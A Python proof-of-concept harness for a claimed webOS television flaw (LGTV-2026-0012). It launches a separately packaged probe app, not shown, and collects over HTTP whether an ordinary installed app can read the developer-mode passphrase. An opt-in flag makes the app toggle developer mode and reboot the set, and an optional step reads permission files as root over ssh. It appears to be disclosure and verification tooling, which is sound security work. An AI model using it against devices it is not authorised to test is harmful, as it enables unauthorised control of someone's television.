#!/usr/bin/env python3
"""LGTV-2026-0012: an installed public-group application reads the
developer-mode passphrase and can change developer mode.

compat.api.json lists the com.palm.service.devmode methods (getDevMode,
getPassphrase, info, quit, setDevMode) in the "public" luna group. Installed
store applications and Developer Mode side-loads hold "public" only.
setDevMode has no authorization check of its own.

The attacker application is app/ (appinfo.json, index.html, icon.png),
packaged with ares-package and installed with ares-install. This script:

  1. runs an HTTP collector for the page's results (CORS open, so the
     installed page can POST to it);
  2. launches the installed application with ares-launch, passing the
     collector URL and a nonce as launch parameters (or prints the command
     with --no-launch);
  3. waits for the results, closes the application, and decides PASS/FAIL.

PASS needs: PalmServiceBridge present; the nonexistent-service control fails;
the public control succeeds; getPassphrase returns returnValue true with a
six-character passphrase. The page never sends the passphrase itself.

--set-devmode on|off is opt-in. It makes the page call setDevMode, which
changes developer mode and reboots the television when the state changes.

--verify CMD is optional and is for verification only. CMD runs one shell
command on the television as root (for example "ssh root@TV"); the script
prints the luna groups the platform generated for the application, to show it
held "public" only. The attack does not use this step.

Exit status: 0 PASS, 1 FAIL, 2 usage or launch error.
Standard library only. Run it against a television you own or may test.
"""

import argparse
import http.server
import json
import secrets
import shlex
import shutil
import subprocess
import sys
import threading
import time
import urllib.request

APP_ID = "com.example.publicprobe"
REQUIRED = ("environment", "control-nonexistent", "control-public", "control-private",
            "getDevMode", "getPassphrase")


def make_handler(results, nonce, quiet=False):
    class Handler(http.server.BaseHTTPRequestHandler):
        def _send(self, code, body=b""):
            self.send_response(code)
            self.send_header("Access-Control-Allow-Origin", "*")
            self.send_header("Access-Control-Allow-Headers", "Content-Type")
            self.send_header("Content-Type", "text/plain")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def do_OPTIONS(self):
            self._send(204)

        def do_POST(self):
            n = int(self.headers.get("Content-Length", "0"))
            try:
                item = json.loads(self.rfile.read(n))
            except ValueError:
                item = {}
            if isinstance(item, dict) and item.get("n") == nonce:
                results[item.get("tag")] = item.get("value")
                if not quiet:
                    print("[result] %s %s" % (item.get("tag"),
                          json.dumps(item.get("value"), sort_keys=True)), flush=True)
            self._send(200)

        def log_message(self, *_args):
            return

    return Handler


def decide(results):
    env = results.get("environment") or {}
    neg = results.get("control-nonexistent") or {}
    pos = results.get("control-public") or {}
    prv = results.get("control-private") or {}
    sec = results.get("getPassphrase") or {}
    return (env.get("PalmServiceBridge") == "function"
            and neg.get("returnValue") is False
            and pos.get("returnValue") is True
            and prv.get("returnValue") is False
            and "Denied method call" in (prv.get("errorText") or "")
            and sec.get("returnValue") is True
            and sec.get("passphraseLength") == 6)


def summary(results):
    env = results.get("environment") or {}
    neg = results.get("control-nonexistent") or {}
    pos = results.get("control-public") or {}
    prv = results.get("control-private") or {}
    st = results.get("getDevMode") or {}
    sec = results.get("getPassphrase") or {}
    print("[=] application identity: %s" % env.get("identifier"))
    print("[=] PalmServiceBridge:    %s" % env.get("PalmServiceBridge"))
    print("[=] control, nonexistent service: returnValue=%s" % neg.get("returnValue"))
    print("[=] control, public method:       returnValue=%s" % pos.get("returnValue"))
    print("[=] control, non-public method:   returnValue=%s errorText=%s"
          % (prv.get("returnValue"), prv.get("errorText")))
    print("[=] getDevMode:                   returnValue=%s enabled=%s"
          % (st.get("returnValue"), st.get("enabled")))
    print("[=] getPassphrase:                returnValue=%s present=%s length=%s"
          % (sec.get("returnValue"), sec.get("passphrasePresent"), sec.get("passphraseLength")))
    if "setDevMode" in results:
        print("[=] setDevMode:                   returnValue=%s"
              % (results["setDevMode"] or {}).get("returnValue"))


def verify_groups(cmd, app_id):
    # store installs: luna-service2; Developer Mode side-loads: luna-service2-dev
    remote = ("cat /var/luna-service2/client-permissions.d/%s*.json "
              "/var/luna-service2-dev/client-permissions.d/%s*.json 2>/dev/null" % (app_id, app_id))
    try:
        out = subprocess.run(shlex.split(cmd) + [remote], capture_output=True,
                             text=True, timeout=30).stdout
    except (OSError, subprocess.SubprocessError) as exc:
        return "verify command failed: %s" % exc
    return out.strip() or "(no client-permissions file found)"


def self_test():
    """Collector and verdict logic only; no television."""
    ok = True
    for label, posts, want in [
        ("affected", {"environment": {"PalmServiceBridge": "function"},
                      "control-nonexistent": {"returnValue": False},
                      "control-public": {"returnValue": True},
                      "control-private": {"returnValue": False, "errorText":
                                          'Denied method call "decryptSdpFile" for category "/crypto"'},
                      "getDevMode": {"returnValue": True, "enabled": True},
                      "getPassphrase": {"returnValue": True, "passphrasePresent": True,
                                        "passphraseLength": 6}}, True),
        ("access denied", {"environment": {"PalmServiceBridge": "function"},
                           "control-nonexistent": {"returnValue": False},
                           "control-public": {"returnValue": True},
                           "control-private": {"returnValue": False, "errorText": "Denied method call"},
                           "getDevMode": {"returnValue": False},
                           "getPassphrase": {"returnValue": False}}, False),
        ("no bridge", {"environment": {"PalmServiceBridge": "undefined"}}, False),
    ]:
        nonce = secrets.token_hex(4)
        results = {}
        httpd = http.server.ThreadingHTTPServer(("127.0.0.1", 0),
                                                make_handler(results, nonce, quiet=True))
        threading.Thread(target=httpd.serve_forever, daemon=True).start()
        url = "http://127.0.0.1:%d/result" % httpd.server_address[1]
        urllib.request.urlopen(urllib.request.Request(
            url, data=json.dumps({"n": "wrong", "tag": "getPassphrase",
                                  "value": {"returnValue": True, "passphraseLength": 6}}).encode()),
            timeout=5).read()
        for tag, value in posts.items():
            urllib.request.urlopen(urllib.request.Request(
                url, data=json.dumps({"n": nonce, "tag": tag, "value": value}).encode(),
                headers={"Content-Type": "text/plain"}), timeout=5).read()
        httpd.shutdown()
        httpd.server_close()
        got = decide(results)
        ok &= got == want
        print("self-test %-14s -> %s %s" % (label, "PASS" if got else "FAIL",
                                             "ok" if got == want else "MISMATCH"))
    print("self-test: OK" if ok else "self-test: FAILED")
    return 0 if ok else 1


def main():
    ap = argparse.ArgumentParser(
        description="Launch the installed public-group probe application and collect "
                    "its com.palm.service.devmode results.")
    ap.add_argument("--self-test", action="store_true",
                    help="check the collector and verdict logic; no television")
    ap.add_argument("--device", metavar="NAME",
                    help="ares-setup-device name of the television")
    ap.add_argument("--serve-ip", metavar="ADDR",
                    help="address of this host as the television reaches it")
    ap.add_argument("--serve-port", type=int, default=8012, metavar="PORT")
    ap.add_argument("--app-id", default=APP_ID)
    ap.add_argument("--wait", type=float, default=45.0, metavar="S")
    ap.add_argument("--no-launch", action="store_true",
                    help="print the ares-launch command instead of running it")
    ap.add_argument("--set-devmode", choices=("on", "off"),
                    help="also call setDevMode (reboots the television if the state changes)")
    ap.add_argument("--verify", metavar="CMD",
                    help="verification only: command that runs one root shell command "
                         "on the television, e.g. 'ssh root@TV'")
    args = ap.parse_args()
    if args.self_test:
        return self_test()
    if not args.serve_ip or not (args.device or args.no_launch):
        ap.error("--serve-ip and --device (or --no-launch) are required")

    nonce = secrets.token_hex(8)
    results = {}
    httpd = http.server.ThreadingHTTPServer(("0.0.0.0", args.serve_port),
                                            make_handler(results, nonce))
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    params = {"report": "http://%s:%d/result" % (args.serve_ip, args.serve_port), "n": nonce}
    if args.set_devmode:
        params["setDevMode"] = args.set_devmode == "on"
    launch = ["ares-launch"] + (["-d", args.device] if args.device else []) + [
        args.app_id, "-p", json.dumps(params)]
    print("[*] collector on :%d, nonce %s" % (args.serve_port, nonce))
    if args.no_launch:
        print("[*] run on the developer host:\n    %s" % " ".join(shlex.quote(a) for a in launch))
    else:
        if not shutil.which("ares-launch"):
            print("[-] ares-launch not found on PATH (install @webos-tools/cli), or use --no-launch")
            httpd.shutdown()
            return 2
        r = subprocess.run(launch, capture_output=True, text=True)
        print("[<] ares-launch: rc=%d %s" % (r.returncode, (r.stdout + r.stderr).strip()))
        if r.returncode != 0:
            httpd.shutdown()
            return 2

    need = REQUIRED + (("setDevMode",) if args.set_devmode else ())
    deadline = time.time() + args.wait
    while time.time() < deadline and not all(t in results for t in need):
        if results.get("environment", {}).get("PalmServiceBridge") not in (None, "function"):
            break
        time.sleep(0.2)

    groups = verify_groups(args.verify, args.app_id) if args.verify else None
    if not args.no_launch and not args.set_devmode:
        subprocess.run(["ares-launch", "-d", args.device, "--close", args.app_id],
                       capture_output=True, text=True)
    httpd.shutdown()

    print()
    summary(results)
    if groups is not None:
        print("[verify] generated luna groups for %s: %s" % (args.app_id, groups))
    ok = decide(results)
    print("[PASS]" if ok else "[FAIL]",
          "installed public-group application read the developer-mode passphrase"
          if ok else "conditions not met (see the lines above)")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
